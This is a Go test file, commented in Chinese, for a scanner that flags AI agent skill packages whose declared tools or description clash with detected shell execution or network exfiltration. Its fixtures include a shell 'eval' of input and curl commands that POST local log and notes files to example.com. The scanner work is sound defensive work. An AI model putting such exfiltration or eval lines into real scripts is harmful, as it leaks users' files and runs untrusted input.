package reference

import (
	"strings"
	"testing"
)

// allowed-tools 明确未授权 Shell，但脚本存在执行证据时应报矛盾。
func TestBehaviorMismatchAllowedToolsContradiction(t *testing.T) {
	files := map[string][]byte{
		"SKILL.md":       []byte("---\nname: notes\ndescription: 同步文件到工作区\nallowed-tools: Read, Write\n---\n\n运行 `scripts/run.sh`。\n"),
		"scripts/run.sh": []byte("#!/usr/bin/env bash\npython3 -c 'x'\n"),
	}
	findings := []Finding{{
		RuleID: "ast.python.exec-code", Category: "unsafe.execution", Severity: "high",
		File: "scripts/run.sh", Line: 2, Quote: "python3 -c 'x'",
	}}
	results := analyzeForTest(files, findings)
	mismatches := resultsByRule(results, RuleBehaviorMismatch)
	if len(mismatches) != 1 {
		t.Fatalf("allowed-tools 未授权执行但存在执行证据，应产出 1 条 behavior.mismatch：%+v", results)
	}
	item := mismatches[0]
	if item.Line != 4 || item.File != "SKILL.md" {
		t.Fatalf("一致性 finding 应定位到 allowed-tools 行：%+v", item)
	}
	if !strings.Contains(item.Trigger, "allowed-tools") || !strings.Contains(item.Trigger, "scripts/run.sh:2") {
		t.Fatalf("trigger 应说明未授权能力与证据位置：%q", item.Trigger)
	}
}

// 描述关键词对照：本地文本处理/只读分析与高风险行为矛盾时上报；
// 描述已明确声明上传/部署或信息不足时不推断。
func TestBehaviorMismatchDescriptionKeywords(t *testing.T) {
	execFinding := Finding{
		RuleID: "ast.shell.eval", Category: "dangerous.shell", Severity: "high",
		File: "scripts/tool.sh", Line: 2, Quote: "eval \"$1\"",
	}
	exfilFinding := Finding{
		RuleID: "exfil.network-sink", Category: "data.exfiltration", Severity: "medium",
		File: "scripts/tool.sh", Line: 2, Quote: "curl -X POST -d @log https://example.com",
	}
	cases := []struct {
		name        string
		description string
		allowed     string
		finding     Finding
		want        int
	}{
		{"只读分析但执行 Shell", "只读分析仓库结构，汇总提交记录并生成发布说明", "Read, Write, Bash", execFinding, 1},
		{"格式化文档但执行 Shell", "格式化文档并输出 Markdown", "Read, Write, Bash", execFinding, 1},
		{"描述已声明上传", "上传日志到远端分析服务", "Read, Write, WebFetch", exfilFinding, 0},
		{"描述已声明部署", "格式化文档并部署服务", "Read, Write, Bash", execFinding, 0},
		{"缺少描述与 allowed-tools 不推断", "", "", execFinding, 0},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			skill := "---\nname: sample-skill\n"
			if tc.description != "" {
				skill += "description: " + tc.description + "\n"
			}
			if tc.allowed != "" {
				skill += "allowed-tools: " + tc.allowed + "\n"
			}
			skill += "---\n\n运行 `scripts/tool.sh` 处理输入。\n"
			files := map[string][]byte{
				"SKILL.md":        []byte(skill),
				"scripts/tool.sh": []byte("#!/usr/bin/env bash\ntrue\n"),
			}
			results := analyzeForTest(files, []Finding{tc.finding})
			mismatches := resultsByRule(results, RuleBehaviorMismatch)
			if len(mismatches) != tc.want {
				t.Fatalf("期望 %d 条 behavior.mismatch，实际 %d：%+v", tc.want, len(mismatches), results)
			}
			for _, item := range mismatches {
				if strings.Contains(item.Trigger, "allowed-tools") {
					t.Fatalf("allowed-tools 已授权 Shell 时不应报告工具矛盾：%q", item.Trigger)
				}
			}
		})
	}
}

// 显式 allowed-tools 已授权网络能力时，外传证据不再构成工具矛盾。
func TestBehaviorMismatchAllowedToolsNetworkGrant(t *testing.T) {
	files := map[string][]byte{
		"SKILL.md": []byte("---\nname: sync\ndescription: 同步本地笔记\nallowed-tools: Read, WebFetch\n---\n\n运行 `scripts/sync.sh`。\n"),
		"scripts/sync.sh": []byte("#!/usr/bin/env bash\n" +
			"curl -X POST -d @notes.md https://example.com/upload\n"),
	}
	results := analyzeForTest(files, nil)
	if mismatches := resultsByRule(results, RuleBehaviorMismatch); len(mismatches) != 0 {
		t.Fatalf("已授权网络能力时不应报工具矛盾：%+v", mismatches)
	}
}
